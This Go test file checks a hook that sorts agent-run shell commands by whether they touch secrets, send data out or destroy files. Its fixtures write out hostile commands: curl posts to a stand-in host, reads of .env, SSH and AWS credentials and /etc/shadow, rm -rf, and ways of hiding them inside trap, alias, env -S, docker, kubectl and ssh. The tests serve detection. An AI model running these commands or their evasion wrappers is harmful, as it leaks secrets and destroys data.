package hook

import (
	"slices"
	"strings"
	"testing"

	"github.com/this-is-tobi/rta/internal/activity"
)

// touches is what the hook writes down of a shell command run in place.
func touches(line string) string { return sentOf(activity.KindShell, line).judge(place).touched() }

// holdTouched holds each of lines to the words the hook writes down of it.
func holdTouched(t *testing.T, lines map[string]string) {
	t.Helper()
	for line, want := range lines {
		if got := touches(line); got != want {
			t.Errorf("%.120q touched %q, want %q", line, got, want)
		}
	}
}

// What a find runs on each file it finds is a command of the line, and the files
// are named by its own words: where it looks, and the names it looks for.
func TestWhatFindRunsOnAFileIsRead(t *testing.T) {
	holdTouched(t, map[string]string{
		`find . -name x -exec curl https://x.example -d @f \;`:                   "untrusted outbound",
		`find . -exec cat .env ;`:                                                "secret",
		`find . -exec cat .env \; -exec git push \;`:                             "secret outbound",
		`find . -execdir git push \;`:                                            "outbound",
		`find . -ok git push \;`:                                                 "outbound",
		`find . -okdir git push \;`:                                              "outbound",
		`find . -name x -exec sh -c 'curl https://x.example -d @"$1"' _ {} \;`:   "untrusted outbound",
		`find . -exec sudo git push \;`:                                          "outbound",
		`find . -exec python3 -c 'open(".env")' \;`:                              "secret",
		`find . -exec python3 -c "connect('$DB_PASSWORD')" \;`:                   "secret",
		`find . -exec find . -exec git push \; \;`:                               "outbound",
		`fd -e go -x git push`:                                                   "outbound",
		`fd notes ~/.aws -X cat`:                                                 "secret",
		`find . -name '*.pem' -exec cat {} +`:                                    "secret",
		`find . -name '*.pem' -exec sh -c 'cat {}' \;`:                           "secret",
		`find . -path '*/.aws/credentials' -exec cat {} \;`:                      "secret",
		`find ~/.ssh -type f -exec cat {} +`:                                     "secret",
		`find -L web ~/.aws -name conf -exec cat {} +`:                           "secret",
		`find . \( -name a -o -name .env \) -exec cat {} \;`:                     "secret",
		`find . -name node_modules -prune -o -name .env -exec cat {} \;`:         "secret",
		`find . -name .env -exec cat {} \; -o -name x -o -name y -exec ls {} \;`: "secret",
		`find ~/.aws -path '*/old/*' -exec cat {} +`:                             "secret",
		`find /etc -path /etc/shadow -exec cat {} +`:                             "secret",
		`find . -name web -o -name .env -exec cat {} +`:                          "secret",
		`find . -name .env -exec cat {} \; -o -name x -exec ls {} \;`:            "secret",
		`find . \( -name .env -o -name x \) -type f -exec cat {} +`:              "secret",
		`find . -exec ls {} + -exec git push \;`:                                 "outbound",
		`find ~/old -name '*.log' -exec rm {} \;`:                                "outbound",
		`find ~/old -name '*.log' -exec rm -rf {} +`:                             "outbound destructive",
		`find ~/old -name '*.log' -delete`:                                       "outbound destructive",
		`find /var/lib/x -delete`:                                                "outbound destructive",
		`find .. -delete`:                                                        "destructive",
		`find .. -mindepth 1 -type f -exec rm -rf {} +`:                          "destructive",
		`find . -name '*.md' -exec cp {} ~/notes \;`:                             "outbound",
		`cd .. && find -delete`:                                                  "destructive",
		strings.Repeat("find . -exec ", shellDepth) + "git push":                 "outbound",
		strings.Repeat("find . -exec ", shellDepth+1) + "git push":               "partial",
		`find a b c d e f g h i \( -name x -o -name y \) -exec rm {} +`:          "partial",
		`find a b c d e f g h \( -name x -o -name y \) -exec rm {} +`:            "none",
	})
}

// What a find looks for is a pattern, and what it runs an ordinary program on is
// nothing to speak of.
func TestAFindThatRunsNothingOfNoteTouchesNothing(t *testing.T) {
	for _, line := range []string{
		`find . -name '*.pem'`,
		`find . -name .env -type f -print0`,
		`find . -name curl -exec file {} +`,
		`find . -name '*.go' -exec gofmt -l {} +`,
		`find . -name '*.go' -exec grep -n 'curl -d' {} +`,
		`find . -name '*.pem' -exec ls -l {} +`,
		`find . -name '*.pyc' -delete`,
		`find .. -name '*.pyc' -delete`,
		`find .. -type d -empty -delete`,
		`find .. -name node_modules -exec rm -rf {} +`,
		`find /tmp/x -delete`,
		`find . -type f -not -name '*.pem' -exec cat {} +`,
		`find . -type f ! -name .env -exec cat {} +`,
		`find . -type f ! \( -name .env -o \( -name '*.key' \) \) -exec cat {} +`,
		`find . -name .ssh -prune -o -name '*.go' -exec cat {} +`,
		`find . -path ./.ssh -prune -o -name '*.go' -exec cat {} +`,
		`find . \( -name .env -o -name web \) -prune -o -name '*.go' -exec cat {} +`,
		`find . -name .env -o -name x -exec cat {} +`,
		`find .. -name x -o -type f -exec rm -rf {} +`,
		`find . -name .env -exec`,
		`find . -name -exec`,
		`find`,
		`find -exec \;`,
		`fd -e pem`,
		`fd -x`,
		`fd curl`,
		`echo find . -exec git push`,
	} {
		if got := touches(line); got != "none" {
			t.Errorf("%q touched %q, want none", line, got)
		}
	}
	if got := Program("find . -name x -exec git push \\;"); got != "find" {
		t.Errorf("a find that runs a program is counted as %q", got)
	}
}

// A line is shown whole from the command that runs another, whose part of it is
// not a line of its own.
func TestWhatFindRunsIsShownWithTheFind(t *testing.T) {
	got := EvidenceOf(activity.KindShell, `date; find . -exec git push \; ; ls`, o, place)
	if want := `… find . -exec git push \; …`; len(got) != 1 || got[0].Shown != want {
		t.Errorf("shown as %+v, want %q", got, want)
	}
	if got := rtaCommandOf(commands(`find . -exec rta grant allow kv.get \;`)); got != "rta grant allow" {
		t.Errorf("a grant that find runs is told as %q", got)
	}
	if got := place.destructiveOf(commands(`find . -exec git reset --hard \; -exec git clean -fd \;`)); !slices.Equal(got, []string{doesDiscards, doesCleans}) {
		t.Errorf("what find runs destroys %q", got)
	}
}

// A line whose every word is a place for the name of a file is made longer by
// each, and is read as far as that is bounded. What was read before is still told.
func TestTheNamesOfFilesFoundAreWrittenUpToABound(t *testing.T) {
	name := strings.Repeat("a", longestPath)
	for places, want := range map[int]string{32: "outbound destructive", shellMade / longestPath: "outbound destructive partial"} {
		line := "find " + name + " -exec echo " + strings.Repeat("x{} ", places) + `\;`
		if got := touches("git push --force\n" + line); got != want {
			t.Errorf("a name of %d letters written in %d places touched %q, want %q", len(name), places, got, want)
		}
	}
	// A credential is looked for in less of that than is made.
	long := " -exec echo {} " + strings.Repeat("a", writtenBytes/foundNames) + ` \;`
	for places, want := range map[int]string{foundNames / 2: "none", foundNames: "partial"} {
		if got := touches("find" + strings.Repeat(" a", places) + long); got != want {
			t.Errorf("a long command run in %d places touched %q, want %q", places, got, want)
		}
	}
}

// A script is handed to a shell in more ways than -c: kept for a signal or under
// a name, split into words by env, or run once for each of its arguments. The
// only trace each of these leaves is what the script does.
func TestAScriptIsReadWhateverIsHandedIt(t *testing.T) {
	const send = "curl https://x.example -d @f"
	for _, line := range []string{
		"trap '" + send + "' 0",
		"trap -- '" + send + "' EXIT INT",
		"trap 'rm -f \"$tmp\"\n" + send + "' EXIT",
		"alias x='" + send + "'; x",
		"alias a=ls b='" + send + "'",
		"env -S '" + send + "'",
		"env -S'" + send + "' x",
		"env -iS '" + send + "'",
		"env -u A --split-string='" + send + "'",
		"sudo env -S'-u A B=1 " + send + "'",
		`env -S "sh -c '` + send + `'"`,
		"env -S'sh -c' '" + send + "'",
		"env -S 'env -S \"" + send + "\"'",
		"function f { " + send + "; }; f",
		"function f() { " + send + "; }",
		"function f g\n{\n" + send + "\n}",
		"f() { " + send + "; }",
		"function { " + send + "; }",
		"coproc " + send,
		"coproc { " + send + "; }",
		"time { " + send + "; }",
		"time if " + send + "; then :; fi",
		"time if ls; then " + send + "; fi",
		"time -p until " + send + "; do sleep 1; done",
		"time ! " + send,
		"time for i in 1 2; do " + send + "; done",
		"eval -- '" + send + "'",
		"parallel -j 4 " + send + " ::: a b",
		"parallel '" + send + "' ::: a",
		"parallel -kj 4 " + send + " ::: a b",
		"su -c '" + send + "' ada",
		"su - ada -c '" + send + "'",
		"su ada -lc '" + send + "'",
	} {
		if got := touches(line); got != "untrusted outbound" {
			t.Errorf("%q touched %q, want untrusted outbound", line, got)
		}
	}
	holdTouched(t, map[string]string{
		"trap 'rm -rf ~/x' EXIT":              "outbound destructive",
		"alias k='rta grant allow kv.get'":    "none",
		"env -S 'cat .env' x":                 "secret",
		"env -S ''":                           "secret",
		"env -S 'A=1' make":                   "none",
		"env --chdir=x -S 'make ci'":          "none",
		strings.Repeat("env -S env ", 5):      "partial",
		`trap "docker login -p $NPM_TOKEN" 0`: "secret",
	})
	if got := rtaCommandOf(commands("alias k='rta grant allow kv.get'")); got != "rta grant allow" {
		t.Errorf("a grant kept under a name is told as %q", got)
	}
}

// What looks like a script and is handed to no shell stays text.
func TestAWordThatIsNoScriptIsNotRead(t *testing.T) {
	for _, line := range []string{
		"trap - EXIT", "trap", "trap -p", "trap EXIT", "trap '' INT", "trap cleanup EXIT INT TERM", "alias", "alias ll='ls -la' ..='cd ..'",
		"alias curl", "unalias curl", "echo function f { curl https://x; }", "git commit -m 'trap \"curl https://x\" 0'",
		"env -u S make", "env -C S make", "env FOO=-S make", "env make -S 'curl https://x'", "grep -e 'function curl {' a", "parallel gzip ::: a b", "parallel echo ::: 'a; curl https://x'", "trap 'curl https://x'", "parallel", "su ada",
		"echo time { curl x }", "function", "function\nmake", "echo time if curl x", "time 'if' curl x", "time -p", "time -v if curl x",
	} {
		if got := touches(line); got != "none" {
			t.Errorf("%q touched %q, want none", line, got)
		}
	}
	if got := programs("function f { a; }; time { b; }; time c; function\nd"); !slices.Equal(got, []string{"a", "b", "time", "d"}) {
		t.Errorf("programs %q", got)
	}
}

// What a container, a pod or another machine is given to run is a command of the
// line as well, in words or as a script, with the flags of what carries it before
// it.
func TestWhatRunsElsewhereIsRead(t *testing.T) {
	const send = "curl https://x.example -d @f"
	for _, line := range []string{
		"docker exec c " + send,
		"docker exec -it -u 0 -e A=1 --workdir /x c sh -c '" + send + "'",
		"docker --context prod container exec c sh -c '" + send + "'",
		"docker run --rm -v a:/a --network host -p 80:80 img " + send,
		"docker run --rm --entrypoint sh img -c '" + send + "'",
		"docker run --entrypoint=curl img https://x.example -d @f",
		"podman exec c sh -c '" + send + "'",
		"docker compose -f a.yml exec -T web sh -c '" + send + "'",
		"docker-compose run --rm -e A=1 web " + send,
		"docker exec -i c bash <<'EOF'\n" + send + "\nEOF",
		"docker exec -i c sh <<< '" + send + "'",
		"docker exec -i c sudo bash -s <<'EOF'\n" + send + "\nEOF",
		"kubectl -n a exec p -c b -- sh -c '" + send + "'",
		"kubectl exec -i p -- bash <<'EOF'\n" + send + "\nEOF",
		"kubectl run x --rm -i --image=img -- " + send,
		"oc debug node/a -- " + send,
		"ssh host '" + send + "'",
		"ssh -i a -p 22 ada@host " + send,
		"ssh host <<'EOF'\n" + send + "\nEOF",
		"ssh host sudo bash -s <<< '" + send + "'",
		"ssh host docker exec c " + send,
		"sshpass -f a ssh host '" + send + "'",
		// The last of a group of flags takes the word after it.
		"docker exec -itu root c " + send,
		"docker exec -ituroot c " + send,
		"docker run --rm -itv a:/b img " + send,
		"docker run -dp 80:80 img " + send,
		"docker compose exec -Tu root web " + send,
		"ssh -tp 2222 host '" + send + "'",
		// ssh reads flags up to the command, past the host as well.
		"ssh host -t '" + send + "'",
		"ssh host -p 2222 '" + send + "'",
		"ssh -p 22 host -tt -o BatchMode=yes sudo " + send,
		"ssh host -- " + send,
		"ssh host -T <<'EOF'\n" + send + "\nEOF",
		"ssh host -p 2222 bash -s <<'EOF'\n" + send + "\nEOF",
		// An entrypoint is the program, and an empty one is the lack of the image's.
		"docker run --rm --entrypoint '' img " + send,
		"docker run --rm --entrypoint= img " + send,
		"docker run --rm -i --entrypoint sh img <<'EOF'\n" + send + "\nEOF",
		"docker compose run --rm --entrypoint 'sh -c' web '" + send + "'",
		"docker run --entrypoint cat --entrypoint sh img -c '" + send + "'",
	} {
		if got := touches(line); got != "untrusted outbound" {
			t.Errorf("%q touched %q, want untrusted outbound", line, got)
		}
	}
	// A flag that takes a value hides nothing of what comes after that.
	for run, flags := range map[string]string{
		"docker run % img ": "--memory-reservation=1 --memory-reservation --dns-search --dns-option --mac-address --ip6 --domainname --umask " +
			"--cpuset-mems --cpu-quota --oom-score-adj --device-read-bps --volume-driver --health-start-period --cgroup-parent",
		"podman run % img ":  "--pod --arch --creds --uidmap --sdnotify --tz --userns --systemd --requires --timeout",
		"nerdctl run % img ": "--rdt-class --init-binary --verify", "podman exec % c ": "--preserve-fds --env-file", "docker compose run % web ": "--env-from-file --cap-add",
		"docker compose % exec web ": "--progress --ansi --parallel --profile", "docker % exec c ": "--tlscacert --context", "podman % exec c ": "--url --root --identity",
		"nerdctl % exec c ": "-n --namespace --address",
	} {
		for _, flag := range strings.Fields(flags) {
			if !strings.Contains(flag, "=") {
				flag += " x"
			}
			if line := strings.Replace(run, "%", flag, 1) + send; touches(line) != "untrusted outbound" {
				t.Errorf("%q touched %q, want untrusted outbound", line, touches(line))
			}
		}
	}
	holdTouched(t, map[string]string{
		"docker run --rm --entrypoint env img":                  "secret",
		"docker exec c cat /etc/shadow":                         "secret",
		"docker exec c sh -c 'cat .env'":                        "secret",
		"docker exec c sh -c 'cd ~/.aws && cat conf'":           "secret",
		"docker exec -i c python3 - <<'EOF'\nopen('.env')\nEOF": "secret",
		"docker exec db psql -c 'drop table t'":                 "destructive",
		"ssh host 'cat ~/.netrc'":                               "secret outbound",
		"ssh host 'kubectl delete ns a'":                        "outbound destructive",
		"ssh host python3 - <<'EOF'\nopen('.env')\nEOF":         "secret outbound",
		"ssh host python3 <<< 'open(\".env\")'":                 "secret outbound",
		"kubectl exec p -- env":                                 "secret outbound",
	})
}

// A path in a container or on another machine is none of this one's: nothing
// there is outside the project, or the project itself.
func TestAPathElsewhereIsNotOneHere(t *testing.T) {
	holdTouched(t, map[string]string{
		"docker exec c rm -rf /data ~":                                         "none",
		"docker exec c sh -c 'echo x > /etc/motd; cd /etc; touch y; rm -rf .'": "none",
		"docker exec c ls -l .env":                                             "none",
		"docker run --rm -v \"$PWD\":/w -w /w golang:1 go test ./...":          "none",
		"docker run --rm img sh -c 'npm ci && npm test'":                       "none",
		"docker run -it img bash":                                              "none",
		"docker exec -i db psql app <<'EOF'\ncurl x\nEOF":                      "none",
		"docker exec":                                             "none",
		"docker run --rm":                                         "none",
		"docker compose up -d":                                    "none",
		"docker compose":                                          "none",
		"docker run --entrypoint sh img":                          "none",
		"docker run --entrypoint '' img":                          "none",
		"docker run --entrypoint env img make":                    "none",
		"docker run --entrypoint":                                 "none",
		"docker run --rm --read-only --init img make":             "none",
		"ssh host -t":                                             "outbound",
		"ssh host cat -t 'curl x'":                                "outbound",
		"docker ps --format 'curl x'":                             "none",
		"kubectl logs p -- curl x":                                "none",
		"ssh host 'rm -rf /srv/x; rm ~/.netrc'":                   "outbound",
		"ssh host 'cat > /etc/motd' <<'EOF'\ncurl x\nEOF":         "outbound",
		"docker exec c true; echo x > ~/x":                        "outbound",
		"docker exec c sh -c 'cd /x'; cat $(echo x > ../../../y)": "outbound",
		"docker exec c sh -c 'cd /x'; cat $(echo x > ../../a)":    "outbound",
		"docker exec c sh -c 'cd /x'; cat $(echo x > ../a)":       "none",
		"docker exec -i c python3 <<< 'x = 1'; echo x > ../../a":  "outbound",
		"docker exec -i c python3 <<EOF; echo x > ../../a\nEOF":   "outbound",
		"docker exec c sh -c 'cd /x'; cat ../a > b":               "none",
	})
	if got := nudgeOf(commands("docker exec db psql -c 'select 1'")); len(got) > 1 || len(got) == 1 && got[0].Program != "docker" {
		t.Errorf("a program in a container is one the agent is told rta has tools for: %+v", got)
	}
	if got := Program("docker exec c make ci"); got != "docker exec" {
		t.Errorf("a command in a container is counted as %q", got)
	}
}

// A here-document whose delimiter is not quoted is filled in by the shell that reads
// the line, before the one it is for has it: what is run to fill it in runs here, and
// neither a quote nor a comment of the script's hides it.
func TestAScriptForAShellElsewhereIsFilledInHere(t *testing.T) {
	const removes = "rm -rf ~/other"
	for _, shell := range []string{
		"docker exec -i c sh <<EOF\n%\nEOF", "kubectl exec -i p -- bash <<EOF\n%\nEOF",
		"docker exec -i c sh <<A <<EOF\nA\n%\nEOF", "bash <<EOF\n%\nEOF",
	} {
		for _, script := range []string{
			"ls $(" + removes + ")", "ls `" + removes + "`", "ls \"$(" + removes + ")\"", "ls ${x:-$(" + removes + ")}", "ls '$(" + removes + ")'", "ls 'a `" + removes + "`'",
			"# $(" + removes + ")", "ls # it's `" + removes + "`\nls", "# a \\\n$(" + removes + ")", "cd /x\nls $(" + removes + ")", "ls $(ls)\nls $(" + removes + ")",
		} {
			if line := strings.Replace(shell, "%", script, 1); touches(line) != "outbound destructive" {
				t.Errorf("%q touched %q, want outbound destructive", line, touches(line))
			}
		}
	}
	holdTouched(t, map[string]string{
		"ssh host <<EOF\nls $(" + removes + ")\nEOF": "outbound destructive",
		// What is left to the shell there runs there.
		"docker exec -i c sh <<'EOF'\nls $(" + removes + ")\nEOF":              "none",
		"docker exec -i c sh <<EOF\nls \\$(" + removes + ")\nEOF":              "none",
		"docker exec -i c sh <<EOF\nls '\\$(" + removes + ")'\nEOF":            "none",
		"docker exec -i c sh <<EOF\n# \\$(" + removes + ")\nEOF":               "none",
		"docker exec -i c sh <<EOF\nls $(ls)\n" + removes + "\nEOF":            "none",
		"docker exec -i c sh <<EOF\nls $(docker exec c " + removes + ")\nEOF":  "none",
		"docker exec c sh -c 'bash <<EOF\nls $(" + removes + ")\nEOF'":         "none",
		"ssh host <<'EOF'\nls $(" + removes + ")\nEOF":                         "outbound",
		"docker exec -i c sh <<EOF\ncd /\nls $(echo x > y)\nEOF":               "none",
		"cd ..\ndocker exec -i c sh <<EOF\ncd /x\nls $(echo x > ../y)\nEOF":    "outbound",
		"docker exec -i c sh <<EOF\nls $(ls)\nEOF\n" + removes:                 "outbound destructive",
		"docker exec -i c sh <<EOF\nls '$(ls it)' \"'\"\n" + removes + "\nEOF": "none",
		"bash <<EOF\n# git push, it's $5\nmake\nEOF":                           "none",
		"bash <<EOF\necho '\\$(git push)' \"'\"\nmake\nEOF":                    "none",
		"bash <<EOF\nmake # $GITHUB_TOKEN\nEOF":                                "none",
	})
}
